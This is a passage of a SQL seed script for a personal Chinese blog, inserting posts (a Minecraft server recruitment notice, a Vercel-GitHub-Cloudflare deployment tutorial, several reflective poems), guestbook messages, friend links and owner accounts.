## 回顾过去，我们已经创作出许许多多具有里程碑意义的内容，不管是突破技术障碍，不断坚持和创新的自研反作弊技术`Dark-天眼`，还是紧跟潮流，匠心打造的`曜石·禁区`，我们始终坚持融会贯通、灵活运用。

# Will We Better?
## 2026年，我们预计产出全新的空岛生存玩法，并将现有的主流游戏业务转移至网易中国版我的世界。在此之前，我们希望招贤纳士，如果你有梦想、有技术、有动力，这里就是你的舞台。请你给我们一个展现自己的机会，让你在这个舞台上发光发热、绽放光彩。

# How To Contact US?
## QQGroup1:680900369

# Final
## 新的一年，我们继续发光发热吧！','Who We Are? DarkStation Minecraft Server 携手探索，共建方块世界 | Hand in hand to explore, co build the block world. What We Do? Da',ARRAY[]::text[],'published','2025-12-31',3) on conflict (slug) do update set title=excluded.title,content=excluded.content,excerpt=excluded.excerpt,tags=excluded.tags,status=excluded.status,published_on=excluded.published_on,read_minutes=excluded.read_minutes,updated_at=now();
insert into posts (id,slug,title,content,excerpt,tags,status,published_on,read_minutes) values (8,'使用-vercel-github-cloudflare-部署你的个人博客','使用 Vercel + Github + CloudFlare 部署你的个人博客','### 部署前需要准备的前置条件
1. 注册三个平台的账号
- Github (https://github.com)
- CloudFlare (https://www.cloudflare-cn.com)
- Vercel (https://vercel.com/)
2. 创建一个用于存储网页源码的 Github Repository，然后找一个你心仪的 **静态网页** 项目进行代码上传，或者可以自己开发一个 **静态** 的网页项目。

3. 创建一个 Vercel 项目

- 进入Vercel Dashboard
- 点击Hobby右侧的下拉箭头 找到个人项目中的新建项目

![image1](https://github.com/DaZiDian/dazidian.github.io/blob/main/img/image.png?raw=true)
- 然后选择刚刚创建好的 Github Repository ，点击右侧的 Import 导入

![createa](https://github.com/DaZiDian/dazidian.github.io/blob/main/img/createa.png?raw=true)

- 之后，可以按照自己的需求进行相应配置的填写（包括根目录、环境变量等），确认无误后方可点击 Deploy 完成创建

![createb](https://github.com/DaZiDian/dazidian.github.io/blob/main/img/createb.png?raw=true)

- 然后我们返回 Vercel Dashboard , 进入项目的详情页，Vercel 会为我们分配一个域名，你可以通过这个域名访问你的博客，预览一下这些内容。

![createc](https://github.com/DaZiDian/dazidian.github.io/blob/main/img/createc.png?raw=true)

4. 使用 CloudFlare 解析域名到 Vercel 项目

- 进入CloudFlare Dashboard
- 进入仪表盘首页，点击加入域

![11](https://github.com/DaZiDian/dazidian.github.io/blob/main/img/11.png?raw=true)

- 然后输入你的域名，选择合适的选项，然后继续

![12](https://github.com/DaZiDian/dazidian.github.io/blob/main/img/12.png?raw=true)

- 选择Free Plan（如果你恰好财力雄厚可以选择更贵的方案，保护效果也会更好）

![13](https://github.com/DaZiDian/dazidian.github.io/blob/main/img/13.png?raw=true)

- 然后点击`继续前往激活`

![14](https://github.com/DaZiDian/dazidian.github.io/blob/main/img/14.png?raw=true)

- 按照 Cloudflare 给出的指示，在你的域名注册商那里将DNS服务器改为 Cloudflare 提供的两个，更改完成后需要等待大概5-20分钟的时间（越知名的注册商通常耗时越小），一切完成后点击刷新状态即可

![15](https://github.com/DaZiDian/dazidian.github.io/blob/main/img/15.png?raw=true)

- 回到Cloudflare Dashboard，检查域名状态是否为 "活动" ，然后我们回到 Vercel 项目中的 Domains 页面

![16](https://github.com/DaZiDian/dazidian.github.io/blob/main/img/16.png?raw=true)

然后点击 Add Domain 添加域名

![17](https://github.com/DaZiDian/dazidian.github.io/blob/main/img/17.png?raw=true)

在这里输入我们刚刚绑定在 Cloudflare 上的活动域名，根据情况进行选择即可。当点击 Save 之后，Vercel 会进行检测，会给你提供一个IP，让你可以在 CloudFlare 上创建一个 A 记录 或者 CNAME 记录，用于指向当前这个站点项目，根据提供的信息进入CloudFlare 进行创建即可。

![18](https://github.com/DaZiDian/dazidian.github.io/blob/main/img/18.png?raw=true)

至此，我们只用了不到半小时就创建好了一个高度可用的个人博客！

','部署前需要准备的前置条件 1. 注册三个平台的账号 Github (https://github.com) CloudFlare (https://www.cloudflare cn.com) Vercel (https://vercel.',ARRAY['Vue3','前端']::text[],'published','2025-12-27',6) on conflict (slug) do update set title=excluded.title,content=excluded.content,excerpt=excluded.excerpt,tags=excluded.tags,status=excluded.status,published_on=excluded.published_on,read_minutes=excluded.read_minutes,updated_at=now();
insert into posts (id,slug,title,content,excerpt,tags,status,published_on,read_minutes) values (7,'forget-it','forget_it','算了吧\
反正他们也会说我不真实','算了吧\ 反正他们也会说我不真实',ARRAY[]::text[],'published','2025-12-05',3) on conflict (slug) do update set title=excluded.title,content=excluded.content,excerpt=excluded.excerpt,tags=excluded.tags,status=excluded.status,published_on=excluded.published_on,read_minutes=excluded.read_minutes,updated_at=now();
insert into posts (id,slug,title,content,excerpt,tags,status,published_on,read_minutes) values (6,'who-am-i','who-am-i','### 他们说，愤世嫉俗是看见太多黑暗。
### 我却觉得，那是因为我们的眼睛，
### 习惯了在烛火中视物。
### 当太阳无法升起时，
### 恨，就成了对光明最固执的思念。

### 我曾是跪在废墟里的园丁，
### 用双手挖掘被践踏的善意，
### 想拼凑出一朵完整的花。
### 直到指甲翻起，泥土浸入伤痕，
### 才在血与泪的倒影里，
### 看清——
### 我打捞的，原是我自己
### 碎了一地的魂魄。

### 而那个想要终结一切故事的夜晚，
### 风很轻。
### 我没有走上天台，
### 而是走上了另一条路。
### 我把写给世界的遗书，
### 一行行，烧成了取暖的篝火。
### 把对准自己的刀锋，
### 一次次，锻造成了开山的斧。

### 我不是奇迹，
### 我是自己的诺亚，
### 在四十个昼夜的暴雨中，
### 亲手建造了
### 方舟。

### “我知道你很痛苦，你受了太多的伤，背负了太多的错。
### 那些离开，不是因为你不够好。
### 那些遗憾，我们可以带着它们一起往前走。
### 那些过错，我们已经用足够多的痛苦偿还了。
### 我看到了你的挣扎，也看到了你的坚韧。
### 我不再讨厌你了，我陪你一起，慢慢好起来。”','他们说，愤世嫉俗是看见太多黑暗。 我却觉得，那是因为我们的眼睛， 习惯了在烛火中视物。 当太阳无法升起时， 恨，就成了对光明最固执的思念。 我曾是跪在废墟里的园丁， 用双手挖掘被践踏的善意， 想拼凑出一朵完整的花。 直到指甲翻起，泥土浸入伤',ARRAY[]::text[],'published','2025-11-29',3) on conflict (slug) do update set title=excluded.title,content=excluded.content,excerpt=excluded.excerpt,tags=excluded.tags,status=excluded.status,published_on=excluded.published_on,read_minutes=excluded.read_minutes,updated_at=now();
insert into posts (id,slug,title,content,excerpt,tags,status,published_on,read_minutes) values (5,'huawei_micro_certification','华为微认证活动——用99换200美元的HCIA-AI认证','# Hello World
## Hello World
### Hello World

**如图所示，这是我刚刚考取的微认证证书。**
据51CTO的活动内容说，只要取得了三次微认证的证书，后面进行一次转换考试，即可获取HCIA-AI的证书了
只花了99元换取200美元的证书？听起来还挺值得的😄

<script>
  Hello!
</script>

```java
print("AAA")
```','Hello World Hello World Hello World 如图所示，这是我刚刚考取的微认证证书。 据51CTO的活动内容说，只要取得了三次微认证的证书，后面进行一次转换考试，即可获取HCIA AI的证书了 只花了99元换取20',ARRAY[]::text[],'published','2025-11-24',3) on conflict (slug) do update set title=excluded.title,content=excluded.content,excerpt=excluded.excerpt,tags=excluded.tags,status=excluded.status,published_on=excluded.published_on,read_minutes=excluded.read_minutes,updated_at=now();
insert into posts (id,slug,title,content,excerpt,tags,status,published_on,read_minutes) values (4,'i_will_miss_you_4ever','光的箴言','不知是什么样的枷锁\
将我囚禁于此地荒芜\
这里没有斑斓的景致\
只有妄图撕裂囚笼的我

不知从何处悠扬歌声\
涤荡我漫无目的的魂灵\
你自天穹降下救赎之光\
我随光而行，逐渐清醒

浮躁与飘忽如尘散去\
沉重的铅甲自周身剥落\
环顾四周，我蓦然明了\
你正是我梦中模糊的轮廓

我奋力奔跑，想要追上\
你却离去得仓促，只余一言\
我拾起字条，怔在原地\
——上面写着：**“爱你，永远。”**','不知是什么样的枷锁\ 将我囚禁于此地荒芜\ 这里没有斑斓的景致\ 只有妄图撕裂囚笼的我 不知从何处悠扬歌声\ 涤荡我漫无目的的魂灵\ 你自天穹降下救赎之光\ 我随光而行，逐渐清醒 浮躁与飘忽如尘散去\ 沉重的铅甲自周身剥落\ 环顾四周，我蓦',ARRAY[]::text[],'published','2025-11-22',3) on conflict (slug) do update set title=excluded.title,content=excluded.content,excerpt=excluded.excerpt,tags=excluded.tags,status=excluded.status,published_on=excluded.published_on,read_minutes=excluded.read_minutes,updated_at=now();
insert into posts (id,slug,title,content,excerpt,tags,status,published_on,read_minutes) values (3,'shouxindeqiangwei','绚烂后枯萎','经过几个圆缺~
有你在~','经过几个圆缺 有你在',ARRAY[]::text[],'published','2025-11-21',3) on conflict (slug) do update set title=excluded.title,content=excluded.content,excerpt=excluded.excerpt,tags=excluded.tags,status=excluded.status,published_on=excluded.published_on,read_minutes=excluded.read_minutes,updated_at=now();
insert into messages (id,nickname,content,published_on,status) values (1,'游客','你好！！！','2026-03-11','approved') on conflict (id) do update set nickname=excluded.nickname,content=excluded.content,published_on=excluded.published_on,status=excluded.status;
insert into messages (id,nickname,content,published_on,status) values (2,'Rex','大老师我爱你','2026-01-24','approved') on conflict (id) do update set nickname=excluded.nickname,content=excluded.content,published_on=excluded.published_on,status=excluded.status;
insert into messages (id,nickname,content,published_on,status) values (3,'CNCG','袜！','2025-12-03','approved') on conflict (id) do update set nickname=excluded.nickname,content=excluded.content,published_on=excluded.published_on,status=excluded.status;
insert into messages (id,nickname,content,published_on,status) values (4,'Tao','你好你好','2025-11-24','approved') on conflict (id) do update set nickname=excluded.nickname,content=excluded.content,published_on=excluded.published_on,status=excluded.status;
insert into messages (id,nickname,content,published_on,status) values (5,'游客','每日测试一下连通性','2025-11-24','approved') on conflict (id) do update set nickname=excluded.nickname,content=excluded.content,published_on=excluded.published_on,status=excluded.status;
insert into messages (id,nickname,content,published_on,status) values (6,'Emma','Hi~','2025-11-22','approved') on conflict (id) do update set nickname=excluded.nickname,content=excluded.content,published_on=excluded.published_on,status=excluded.status;
insert into messages (id,nickname,content,published_on,status) values (7,'游客','这是一个测试~','2025-11-21','approved') on conflict (id) do update set nickname=excluded.nickname,content=excluded.content,published_on=excluded.published_on,status=excluded.status;
insert into friends (id,name,url,description,logo_url,status) values (1,'Jianyue Hugo Liang','https://jhl.idv.hk','Developer, translator and student in Tokyo.','https://jhl.idv.hk/apple-touch-icon.png','approved') on conflict (id) do update set name=excluded.name,url=excluded.url,description=excluded.description,logo_url=excluded.logo_url;
insert into friends (id,name,url,description,logo_url,status) values (2,'Zhong Website','https://zhongweb.cn','医学生×互联网折腾爱好者','https://zhongweb.cn/icons/icon-512.png','approved') on conflict (id) do update set name=excluded.name,url=excluded.url,description=excluded.description,logo_url=excluded.logo_url;
insert into friends (id,name,url,description,logo_url,status) values (3,'Yanmo的个人博客','https://www.13140120.xyz/','','https://www.13140120.xyz/log.jpg','approved') on conflict (id) do update set name=excluded.name,url=excluded.url,description=excluded.description,logo_url=excluded.logo_url;
insert into friends (id,name,url,description,logo_url,status) values (4,'cncg.me','https://cncg.me','博客+产品站点','https://cncg.me/CNCG-Logo.jpg','approved') on conflict (id) do update set name=excluded.name,url=excluded.url,description=excluded.description,logo_url=excluded.logo_url;
insert into friends (id,name,url,description,logo_url,status) values (5,'z0z0r4''s Blog','https://blog.z0z0r4.top/','A Long Long Way','https://blog.z0z0r4.top/avatar/avatar.jpg','approved') on conflict (id) do update set name=excluded.name,url=excluded.url,description=excluded.description,logo_url=excluded.logo_url;
insert into friends (id,name,url,description,logo_url,status) values (6,'小夏的个人空间','https://taoi.me','','https://xxpic.pages.dev/xx.jpg','approved') on conflict (id) do update set name=excluded.name,url=excluded.url,description=excluded.description,logo_url=excluded.logo_url;
insert into friends (id,name,url,description,logo_url,status) values (7,'SmallCoral的水族馆','https://smallcoral.github.io/','小珊瑚的个人博客','https://smallcoral.github.io/images/resource/user.png','approved') on conflict (id) do update set name=excluded.name,url=excluded.url,description=excluded.description,logo_url=excluded.logo_url;
insert into friends (id,name,url,description,logo_url,status) values (8,'5ime','https://5ime.cn','5ime.cn','https://cdn.jsdelivr.net/gh/5ime/img/avatar.jpg','approved') on conflict (id) do update set name=excluded.name,url=excluded.url,description=excluded.description,logo_url=excluded.logo_url;
select setval(pg_get_serial_sequence('messages','id'), (select max(id) from messages));
select setval(pg_get_serial_sequence('friends','id'), (select max(id) from friends));
insert into users (email,display_name,role) values ('dazidian@vip.qq.com','DaZiDian','owner'),('dz1d07@outlook.com','DaZiDian','owner') on conflict (email) do nothing;
commit;
